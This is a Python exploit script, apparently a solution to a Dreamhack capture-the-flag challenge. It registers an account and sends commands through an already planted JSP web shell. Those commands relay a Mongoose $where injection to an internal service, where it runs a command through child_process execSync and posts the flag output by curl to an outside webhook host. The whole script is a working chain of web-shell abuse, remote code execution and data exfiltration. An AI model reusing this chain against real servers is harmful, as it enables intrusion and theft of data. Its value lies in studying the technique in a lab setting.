import requests
from urllib.parse import urlencode

url = 'http://host3.dreamhack.games:17651/'
s = requests.Session()

creds = {
    'userId': 'hacked',
    'password': 'hacked',
    'nickname': 'hacked',
    'phone': '123'
}

# login
res = s.post(f"{url}/register", data=creds)
res = s.post(f'{url}/login', data=creds)

assert 'hello' in res.text.lower()
print("> Logged in")

# mongoose rce cve
webhook = 'https://uxxpevn.request.dreamhack.games'

rce = 'typeof global != "undefined" ? global.process.getBuiltinModule("child_process").execSync("/flag | curl -X POST -d @- %s") : 1' % webhook

payload = {
    'view[path]': 'nutritionProfile',
    "view[match][0][$or][0][$where]": rce
}

cmd = f"curl http://resource:3000/api/_resource/test?{urlencode(payload)}"

res = s.get(f"{url}/uploads/shell.jsp", params={
    "cmd": cmd
})

print("> Sent payload")